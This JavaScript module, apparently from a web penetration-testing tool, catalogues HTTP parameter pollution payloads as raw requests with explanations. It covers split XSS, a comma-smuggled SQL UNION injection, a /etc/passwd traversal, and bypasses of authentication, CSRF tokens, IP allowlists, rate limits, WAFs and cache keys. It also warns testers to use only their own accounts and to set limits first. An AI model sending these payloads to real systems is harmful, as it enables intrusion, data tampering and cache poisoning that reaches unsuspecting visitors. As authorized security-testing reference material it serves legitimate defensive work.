const CHANGES_DATA = 'Changes data or signs in if it works. Use your own test account and test records only.'
const POISONS_CACHE = 'Can leave a bad page in a shared cache that real visitors then receive. Keep a unique cb= value in every request so only you can hit the stored copy.'
const LOCKS_ACCOUNTS = 'Wrong passwords can lock accounts. Use only accounts you created for the test.'
const HEAVY = 'Large or repeated requests can slow the target. Agree on limits first and start small.'

const HTTP_PARAMETER_POLLUTION_CATEGORIES = {
  GET_POLLUTION: 'GET Parameter Pollution',
  POST_POLLUTION: 'POST Parameter Pollution',
  COOKIE_POLLUTION: 'Cookie Pollution',
  HEADER_INJECTION: 'HTTP Header Injection',
  PARSING_CONFUSION: 'Backend Parsing Confusion',
  WAF_BYPASS: 'WAF Bypass Techniques',
  CACHE_POISONING: 'Cache Poisoning',
  FILTER_EVASION: 'Input Filter Evasion'
};

const payloads = {
  GET_POLLUTION: [
    {
      name: 'Basic GET Parameter Duplication',
      description: 'Duplicate URL parameters to test backend handling',
      payload: `GET /search?query=safe&query=<script>alert(1)</script> HTTP/1.1
Host: example.com`,
      explanation: 'Different backends handle duplicate parameters differently. Some take first value, some take last, some concatenate. This can bypass filters.'
    },
    {
      name: 'GET Parameter Array Injection',
      description: 'Use array notation to inject multiple values',
      payload: `GET /filter?id=1&id=2&id=3&id=999 HTTP/1.1
Host: example.com

GET /filter?id[]=1&id[]=2&id[]=999 HTTP/1.1
Host: example.com`,
      explanation: 'Some backends interpret id[] as array parameter. Can be used to access multiple records or escalate privileges.'
    },
    {
      name: 'GET Parameter Precedence Testing',
      description: 'Test which duplicate parameter is processed',
      payload: `GET /api/user?user_id=1&user_id=2&user_id=PAYLOAD HTTP/1.1
Host: example.com`,
      explanation: 'Insert payload in third duplicate parameter to test which one backend processes. Results show parameter precedence.'
    },
    {
      name: 'GET Encoding Pollution',
      description: 'Mix encoded and unencoded duplicate parameters',
      payload: `GET /page?filter=admin&filter=%61%64%6d%69%6e&filter=%2e%2e%2fadmin HTTP/1.1
Host: example.com`,
      explanation: 'Different encoding levels can bypass filter rules. Some backends decode multiple times, others inconsistently.'
    },
    {
      name: 'GET Null Byte',
      description: 'Inject null bytes to truncate parameter handling',
      payload: `GET /download?file=document.pdf%00.txt HTTP/1.1
Host: example.com`,
      explanation: 'Old runtimes cut the name at the null byte, so the extension check and the file system see different names. Current ones reject it.'
    }
  ],

  POST_POLLUTION: [
    {
      name: 'Basic POST Parameter Duplication',
      warning: CHANGES_DATA,
      description: 'Duplicate POST parameters in request body',
      payload: `POST /login HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

username=admin&username=victim&password=test&password=wrong`,
      explanation: 'POST parameter duplication can cause different backend systems to process different values, allowing bypass of authentication.'
    },
    {
      name: 'Mixed GET/POST Parameter Pollution',
      description: 'Duplicate parameters across both GET and POST',
      payload: `POST /api/update?id=1&id=999 HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

id=2&action=view&action=edit`,
      explanation: 'Some backends merge GET and POST parameters. Can cause conflicting values that confuse backend logic.'
    },
    {
      name: 'POST Repetition Check',
      warning: HEAVY,
      description: 'Send the same parameter many times',
      payload: `POST /api/validate HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=tester%2B1@pentest.example&email=tester%2B2@pentest.example&email=tester%2B3@pentest.example&email=tester%2B4@pentest.example&email=tester%2B5@pentest.example&email=tester%2B6@pentest.example&email=tester%2B7@pentest.example&email=tester%2B8@pentest.example&email=tester%2B9@pentest.example&email=tester%2B10@pentest.example&email=tester%2B11@pentest.example&email=tester%2B12@pentest.example&email=tester%2B13@pentest.example&email=tester%2B14@pentest.example&email=tester%2B15@pentest.example&email=tester%2B16@pentest.example&email=tester%2B17@pentest.example&email=tester%2B18@pentest.example&email=tester%2B19@pentest.example&email=tester%2B20@pentest.example`,
      explanation: 'Shows whether the server limits repeated parameters, and whether it handles 1 or 20 values, for example by sending 20 emails.'
    },
    {
      name: 'POST Form-Data Pollution',
      warning: CHANGES_DATA,
      description: 'Duplicate parameters in multipart form data',
      payload: `POST /upload HTTP/1.1
Host: example.com
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="user_role"

user
------Boundary
Content-Disposition: form-data; name="user_role"

admin
------Boundary--`,
      explanation: 'Multipart form handling differs between backends. Can override expected values with duplicate field names.'
    },
    {
      name: 'POST Parameter Override',
      warning: CHANGES_DATA,
      description: 'Place legitimate parameter before malicious duplicate',
      payload: `POST /profile HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

username=john_doe&username=admin&is_premium=false&is_premium=true`,
      explanation: 'First parameter passes security checks, second overrides backend logic depending on processing order.'
    }
  ],

  COOKIE_POLLUTION: [
    {
      name: 'Basic Cookie Duplication',
      description: 'Send duplicate cookies with different values',
      payload: `GET / HTTP/1.1
Host: example.com
Cookie: user_id=1; user_id=999; session_id=abc; session_id=def`,
      explanation: 'Different backend frameworks prioritize cookies differently. Can override authentication or session tokens.'
    },
    {
      name: 'Cookie Name Variation',
      description: 'Use similar cookie names to confuse backend',
      payload: `GET / HTTP/1.1
Host: example.com
Cookie: admin=false; Admin=true; ADMIN=yes; admin_flag=1`,
      explanation: 'Case sensitivity and naming variation can confuse cookie parsing. May lead to privilege escalation.'
    },
    {
      name: 'Session Cookie Override',
      description: 'Attempt to override session with privilege escalation',
      payload: `GET /admin HTTP/1.1
Host: example.com
Cookie: session_token=VALID_USER_TOKEN; session_token=CRAFTED_ADMIN_TOKEN; user_role=admin; user_role=superadmin`,
      explanation: 'Sending multiple session values tests if backend properly validates cookie hierarchy and precedence.'
    },
    {
      name: 'Cookie Path Pollution',
      description: 'Inject path traversal in cookie values',
      payload: `GET / HTTP/1.1
Host: example.com
Cookie: redirect=/safe; redirect=../admin; callback=/home; callback=../../sensitive`,
      explanation: 'Cookie values containing paths can be exploited to redirect to unintended locations or access restricted areas.'
    }
  ],

  HEADER_INJECTION: [
    {
      name: 'Host Header Pollution',
      warning: POISONS_CACHE,
      description: 'Inject multiple Host headers for cache poisoning',
      payload: `GET /?cb={UNIQUE_VALUE} HTTP/1.1
Host: example.com
Host: {CALLBACK_HOST}
X-Forwarded-Host: {CALLBACK_HOST}
X-Original-Host: {CALLBACK_HOST}`,
      explanation: 'Different systems may process different host headers. Can poison caches or bypass host-based access controls.'
    },
    {
      name: 'Content-Type Header Pollution',
      description: 'Send conflicting Content-Type headers',
      payload: `POST /api HTTP/1.1
Host: example.com
Content-Type: application/json
Content-Type: application/x-www-form-urlencoded

{"payload": "json", "x": "&payload=form&y="}`,
      explanation: 'Backend may interpret body based on last Content-Type header, bypassing JSON/form validation.'
    },
    {
      name: 'Authorization Header Duplication',
      description: 'Duplicate authorization headers with different values',
      payload: `GET /api/admin HTTP/1.1
Host: example.com
Authorization: Bearer VALID_TOKEN
Authorization: Bearer INVALID_TOKEN
X-API-Key: key1
X-API-Key: {YOUR_OTHER_KEY}`,
      explanation: 'Proxy or load balancer may process first auth, application may process second. Can bypass authentication.'
    },
    {
      name: 'X-Forwarded-For Pollution',
      description: 'Multiple X-Forwarded-For headers for IP bypass',
      payload: `GET /admin HTTP/1.1
Host: example.com
X-Forwarded-For: 192.168.1.1
X-Forwarded-For: 127.0.0.1
X-Real-IP: 10.0.0.1
X-Client-IP: 127.0.0.1`,
      explanation: 'WAF or IP whitelist may take first header, application may take last. Can bypass IP-based restrictions.'
    },
    {
      name: 'User-Agent Handling',
      description: 'Send a marked User-Agent twice',
      payload: `GET / HTTP/1.1
Host: example.com
User-Agent: rootbook-probe'"<b>test</b>
User-Agent: rootbook-probe-2`,
      explanation: 'Look for the marker in logs and admin pages. Bold text there means the value is not encoded.'
    }
  ],

  PARSING_CONFUSION: [
    {
      name: 'Semicolon as Separator',
      description: 'Check whether ; starts a new parameter',
      payload: `GET /download?file=document.pdf;backup=../../etc/passwd HTTP/1.1
Host: example.com`,
      explanation: 'Some older Java, Perl, Ruby and Python stacks split on ; while the proxy in front does not, so the second parameter goes unchecked.'
    },
    {
      name: 'Parameter Delimiter Confusion',
      description: 'Mix different parameter delimiters',
      payload: `GET /api?param1=value1&param2=value2;param3=PAYLOAD HTTP/1.1
Host: example.com`,
      explanation: 'Some backends accept both & and ; as delimiters. Can inject extra parameters to override values.'
    },
    {
      name: 'Case Sensitivity Confusion',
      description: 'Use mixed case in parameter names',
      payload: `GET /admin?ID=1&Id=2&iD=PAYLOAD&id=999 HTTP/1.1
Host: example.com`,
      explanation: 'Case-insensitive parameters may be processed multiple times by different backend components.'
    },
    {
      name: 'Whitespace Character Injection',
      description: 'Use different whitespace characters in parsing',
      payload: `GET /admin?user%20id=1&user%09id=2&user%0aid=ADMIN HTTP/1.1
Host: example.com`,
      explanation: 'Tab (%09) and newline (%0a) can bypass parameter parsing in some frameworks.'
    },
    {
      name: 'Encoded Ampersand',
      description: 'Add a parameter to a request the server makes for you',
      payload: `GET /page?name=test%26admin%3Dtrue HTTP/1.1
Host: example.com`,
      explanation: 'If the server pastes the decoded value into its own request to an internal API, that API sees an extra admin parameter.'
    }
  ],

  WAF_BYPASS: [
    {
      name: 'Payload in Pieces',
      description: 'Split a payload over repeated parameters',
      payload: `GET /search?q=<script>alert(1)//&q=</script> HTTP/1.1
Host: example.com`,
      explanation: 'For servers that join values with a comma, such as ASP.NET. The // turns the comma into a comment, and neither half is a complete payload to a filter.'
    },
    {
      name: 'Encoded Payload in Pieces',
      description: 'The same split, URL encoded',
      payload: `GET /filter?search=%3Cscript%3Ealert(1)//&search=%3C%2Fscript%3E HTTP/1.1
Host: example.com`,
      explanation: 'For servers that join values with a comma. Helps when the filter checks the raw text and the server decodes it.'
    },
    {
      name: 'Parameter Name Obfuscation',
      description: 'Use confusing parameter names to bypass WAF rules',
      payload: `GET /api?a=1&b_=2&c__=PAYLOAD&___d=test HTTP/1.1
Host: example.com`,
      explanation: 'WAF whitelist may miss parameters with extra underscores that backend strips during parsing.'
    },
    {
      name: 'Numeric Parameter Bypass',
      description: 'Use numeric parameter duplication for WAF bypass',
      payload: `GET /page?1=safe&1=payload&2=test&2=admin HTTP/1.1
Host: example.com`,
      explanation: 'Some WAF rules don\'t apply to numeric parameter names, allowing payload injection.'
    },
    {
      name: 'Null Parameter Byte Bypass',
      description: 'Inject null bytes to truncate WAF checks',
      payload: `GET /search?q=safe%00&q=<script>alert(1)</script> HTTP/1.1
Host: example.com`,
      explanation: 'WAF may stop processing at null byte while backend processes full value after it.'
    }
  ],

  CACHE_POISONING: [
    {
      name: 'Unkeyed Duplicate',
      warning: POISONS_CACHE,
      description: 'Check whether the cache ignores the second value',
      payload: `GET /page?cb={UNIQUE_VALUE}&lang=en&lang=rootbook-probe HTTP/1.1
Host: example.com`,
      explanation: 'Send it twice, then ask for ?cb={UNIQUE_VALUE}&lang=en. If the probe text comes back, the cache treats both addresses as the same page.'
    },
    {
      name: 'UTF-8 Normalization Bypass',
      warning: POISONS_CACHE,
      description: 'Use UTF-8 encoding variations to bypass cache',
      payload: `GET /page?cb={UNIQUE_VALUE}&search=caf%C3%A9&search=cafe%CC%81 HTTP/1.1
Host: example.com`,
      explanation: 'Different UTF-8 normalization (é vs e + combining mark) creates different cache keys but same value.'
    },
    {
      name: 'Query String Reordering Cache Poison',
      warning: POISONS_CACHE,
      description: 'Reorder parameters to create cache poisoning opportunity',
      payload: `GET /product?cb={UNIQUE_VALUE}&id=123&sort=name HTTP/1.1
Host: example.com

GET /product?cb={UNIQUE_VALUE}&sort=name&id=123 HTTP/1.1
Host: example.com`,
      explanation: 'Different copies for the same page show that parameter order is part of the cache key.'
    },
    {
      name: 'Long Value',
      warning: HEAVY,
      description: 'Check how the cache and the server handle a long value',
      payload: `GET /api?cb={UNIQUE_VALUE}&data=short&data=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA HTTP/1.1
Host: example.com`,
      explanation: 'A stored error page (such as 414 or 400) for a normal address is a cache problem. Raise the length step by step.'
    }
  ],

  FILTER_EVASION: [
    {
      name: 'Input Validation Duplicate Bypass',
      warning: CHANGES_DATA,
      description: 'Bypass input validation with duplicate parameters',
      payload: `POST /api/user HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

email=allowed@pentest.example&email=blocked@pentest.example&action=create`,
      explanation: 'Validation may check first parameter, but backend processes last. Can bypass email/domain filters.'
    },
    {
      name: 'XSS Filter Evasion via Pollution',
      description: 'Split an image tag over two values',
      payload: `GET /comment?text=<img%20src=x%20&text=%20onerror=alert(1)> HTTP/1.1
Host: example.com`,
      explanation: 'For servers that join values with a comma. It lands between two attributes, where the browser ignores it.'
    },
    {
      name: 'SQL Injection Filter Evasion',
      description: 'Hide the joining commas in SQL comments',
      payload: `GET /profile?id=1/*&id=*/UNION/*&id=*/SELECT/*&id=*/@@version--%20- HTTP/1.1
Host: example.com`,
      explanation: 'For SQL Server behind ASP.NET, which joins values with a comma. Each comma ends up inside /* */. Match the number of columns first.'
    },
    {
      name: 'CSRF Token Bypass with Pollution',
      description: 'Override CSRF token with duplicate parameter',
      payload: `POST /action HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded

csrf_token=VALID_TOKEN&csrf_token=INVALID_TOKEN&action=view`,
      explanation: 'CSRF validation may use first token, action processing uses last parameters. Can bypass CSRF checks.'
    },
    {
      name: 'Rate Limiting Bypass via Pollution',
      warning: LOCKS_ACCOUNTS,
      description: 'Send several names in one login request',
      payload: `GET /api/login?username={YOUR_TEST_USER_1}&username={YOUR_TEST_USER_2}&password=wrong HTTP/1.1
Host: example.com`,
      explanation: 'If the limit counts one name while the server checks another, guesses can go uncounted.'
    }
  ]
};

export function getAllCategories() {
  return Object.entries(HTTP_PARAMETER_POLLUTION_CATEGORIES).map(([key, label]) => ({
    key,
    label
  }));
}

export function getPayloadsByCategory(categoryKey) {
  const categoryPayloads = payloads[categoryKey];
  return categoryPayloads || [];
}

export function getAllPayloads() {
  const allPayloads = [];
  Object.keys(payloads).forEach(category => {
    allPayloads.push(...payloads[category]);
  });
  return allPayloads;
}

export function searchPayloads(query) {
  const lowerQuery = query.toLowerCase();
  return getAllPayloads().filter(
    payload =>
      payload.name.toLowerCase().includes(lowerQuery) ||
      payload.description.toLowerCase().includes(lowerQuery) ||
      payload.payload.toLowerCase().includes(lowerQuery)
  );
}

// PHP, Tomcat, ASP.NET and Perl follow the table in the OWASP Web Security Testing Guide 4.2 (WSTG-INPV-04).
// The other rows are the frameworks' usual defaults. Proxies and settings change them.
export const BACKEND_PARSING_BEHAVIORS = [
  { backend: 'PHP / Apache', behavior: 'Uses the last value', example: '?id=1&id=2 → 2' },
  { backend: 'JSP, Servlet / Tomcat', behavior: 'getParameter() uses the first value', example: '?id=1&id=2 → 1' },
  { backend: 'ASP.NET / IIS', behavior: 'Joins all values with a comma', example: '?id=1&id=2 → 1,2' },
  { backend: 'Python / Django', behavior: 'GET["id"] uses the last value; getlist() returns all', example: '?id=1&id=2 → 2' },
  { backend: 'Python / Flask', behavior: 'args["id"] uses the first value; getlist() returns all', example: '?id=1&id=2 → 1' },
  { backend: 'Node.js / Express', behavior: 'Turns repeated values into an array', example: "?id=1&id=2 → ['1', '2']" },
  { backend: 'Ruby on Rails', behavior: 'Uses the last value', example: '?id=1&id=2 → 2' },
  { backend: 'Perl CGI / Apache', behavior: 'param() uses the first value in scalar context', example: '?id=1&id=2 → 1' }
];
